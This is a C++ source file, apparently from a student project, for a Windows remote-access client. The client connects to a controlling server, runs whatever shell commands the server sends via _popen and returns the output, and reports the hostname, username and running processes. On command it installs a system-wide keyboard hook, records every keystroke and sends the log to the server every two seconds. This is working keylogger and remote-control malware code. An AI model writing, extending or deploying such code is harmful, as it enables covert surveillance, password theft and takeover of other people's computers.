#include "LPTF_Client.hpp"
#include <iostream>
#include <string>
#include <windows.h>
#include <tlhelp32.h>
#include <lmcons.h>
#include <chrono>

// ── Variables statiques pour le keylogger ────────────────────────────────────
static HHOOK        keyboardHook = nullptr;
static std::string  keylogBuffer;

// ── Callback du hook clavier ─────────────────────────────────────────────────
static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode >= 0 && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT* kb = reinterpret_cast<KBDLLHOOKSTRUCT*>(lParam);
        keylogBuffer += "[" + std::to_string(kb->vkCode) + "]";
    }
    return CallNextHookEx(keyboardHook, nCode, wParam, lParam);
}

// ── Constructeur par défaut ──────────────────────────────────────────────────
LPTF_Client::LPTF_Client()
    : _keylogging(false)
    , _lastKeylogSend(std::chrono::steady_clock::now())
{
}

// ── Constructeur par copie ───────────────────────────────────────────────────
LPTF_Client::LPTF_Client(const LPTF_Client& other)
    : _socket(other._socket)
    , _keylogging(other._keylogging)
    , _lastKeylogSend(other._lastKeylogSend)
{
}

// ── Opérateur d'affectation ──────────────────────────────────────────────────
LPTF_Client& LPTF_Client::operator=(const LPTF_Client& other)
{
    if (this != &other) {
        _socket         = other._socket;
        _keylogging     = other._keylogging;
        _lastKeylogSend = other._lastKeylogSend;
    }
    return *this;
}

// ── Destructeur ──────────────────────────────────────────────────────────────
LPTF_Client::~LPTF_Client()
{
    if (_keylogging)
        stopKeylog();
    disconnect();
}

// ── connect() ────────────────────────────────────────────────────────────────
bool LPTF_Client::connect(const std::string& ip, int port)
{
    return _socket.connectTo(ip, port);
}

// ── disconnect() ─────────────────────────────────────────────────────────────
void LPTF_Client::disconnect()
{
    _socket.disconnect();
}

// ── getSysInfo() ─────────────────────────────────────────────────────────────
std::string LPTF_Client::getSysInfo()
{
    char hostname[256];
    gethostname(hostname, sizeof(hostname));

    char username[UNLEN + 1];
    DWORD usernameLen = UNLEN + 1;
    GetUserNameA(username, &usernameLen);

    OSVERSIONINFOA osInfo;
    osInfo.dwOSVersionInfoSize = sizeof(osInfo);
    GetVersionExA(&osInfo);

    std::string result;
    result += "Hostname : " + std::string(hostname) + "\n";
    result += "Username : " + std::string(username) + "\n";
    result += "OS       : Windows " + std::to_string(osInfo.dwMajorVersion)
           + "." + std::to_string(osInfo.dwMinorVersion);

    return result;
}

// ── getProcessList() ─────────────────────────────────────────────────────────
std::string LPTF_Client::getProcessList()
{
    std::string result;

    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE)
        return "Erreur snapshot processus";

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(snapshot, &pe)) {
        do {
            result += std::to_string(pe.th32ProcessID)
                   + " - " + pe.szExeFile + "\n";
        } while (Process32Next(snapshot, &pe));
    }

    CloseHandle(snapshot);
    return result;
}

// ── execCommand() ────────────────────────────────────────────────────────────
std::string LPTF_Client::execCommand(const std::string& cmd)
{
    std::string result;
    char buffer[256];

    FILE* pipe = _popen(cmd.c_str(), "r");
    if (!pipe)
        return "Erreur exécution commande";

    while (fgets(buffer, sizeof(buffer), pipe) != nullptr)
        result += buffer;

    _pclose(pipe);
    return result;
}

// ── startKeylog() ────────────────────────────────────────────────────────────
void LPTF_Client::startKeylog()
{
    _keylogging     = true;
    keylogBuffer    = "";
    _lastKeylogSend = std::chrono::steady_clock::now();
    keyboardHook    = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
}

// ── stopKeylog() ─────────────────────────────────────────────────────────────
void LPTF_Client::stopKeylog()
{
    _keylogging = false;
    if (keyboardHook) {
        UnhookWindowsHookEx(keyboardHook);
        keyboardHook = nullptr;
    }
}

// ── sendKeylogBuffer() ───────────────────────────────────────────────────────
// Envoie le buffer keylog accumulé puis le vide
void LPTF_Client::sendKeylogBuffer()
{
    if (keylogBuffer.empty())
        return;

    LPTF_Packet packet;
    packet.setType(PacketType::RES_KEYLOG);
    packet.setStatus(PacketStatus::SUCCESS);
    packet.setPayload(keylogBuffer);

    _socket.sendRawData(packet.serialize());

    keylogBuffer    = "";
    _lastKeylogSend = std::chrono::steady_clock::now();
}

// ── run() ────────────────────────────────────────────────────────────────────
void LPTF_Client::run()
{
    // On passe la socket en mode non-bloquant pour pouvoir
    // envoyer le keylog périodiquement sans attendre recv()
    u_long mode = 1;
    SOCKET sock = _socket.getClients().empty()
        ? INVALID_SOCKET : _socket.getClients()[0];
    (void)sock;

    while (_socket.isRunning()) {

        // ── Envoi périodique du keylog (toutes les 2 secondes) ──────────────
        if (_keylogging) {
            auto now     = std::chrono::steady_clock::now();
            auto elapsed = std::chrono::duration_cast<std::chrono::seconds>
                           (now - _lastKeylogSend).count();

            if (elapsed >= 2)
                sendKeylogBuffer();

            // Pompage des messages Windows pour que le hook fonctionne
            MSG msg;
            while (PeekMessage(&msg, NULL, 0, 0, PM_REMOVE))
                DispatchMessage(&msg);
        }

        // ── Vérification non-bloquante des données entrantes ─────────────────
        fd_set readfds;
        FD_ZERO(&readfds);

        // On récupère la socket interne via un select rapide
        timeval timeout;
        timeout.tv_sec  = 0;
        timeout.tv_usec = 100000; // 100ms

        std::vector<uint8_t> data = _socket.receiveRawData();
        if (data.empty())
            break;

        LPTF_Packet request;
        if (!request.deserialize(data))
            continue;

        LPTF_Packet response;
        response.setStatus(PacketStatus::SUCCESS);

        switch (request.getType()) {
            case PacketType::GET_SYSINFO:
                response.setType(PacketType::RES_SYSINFO);
                response.setPayload(getSysInfo());
                _socket.sendRawData(response.serialize());
                break;

            case PacketType::GET_PROCESSES:
                response.setType(PacketType::RES_PROCESSES);
                response.setPayload(getProcessList());
                _socket.sendRawData(response.serialize());
                break;

            case PacketType::EXEC_CMD:
                response.setType(PacketType::RES_CMD);
                response.setPayload(execCommand(request.getPayloadStr()));
                _socket.sendRawData(response.serialize());
                break;

            case PacketType::START_KEYLOG:
                startKeylog();
                response.setType(PacketType::RES_KEYLOG);
                response.setPayload("Keylog démarré");
                _socket.sendRawData(response.serialize());
                break;

            case PacketType::STOP_KEYLOG:
                sendKeylogBuffer();
                stopKeylog();
                response.setType(PacketType::RES_KEYLOG);
                response.setPayload("Keylog stoppé");
                _socket.sendRawData(response.serialize());
                break;

            default:
                response.setType(PacketType::PACKET_ERROR);
                response.setStatus(PacketStatus::PACKET_ERROR);
                _socket.sendRawData(response.serialize());
                break;
        }
    }
}

// ── isKeylogging() ───────────────────────────────────────────────────────────
bool LPTF_Client::isKeylogging() const
{
    return _keylogging;
}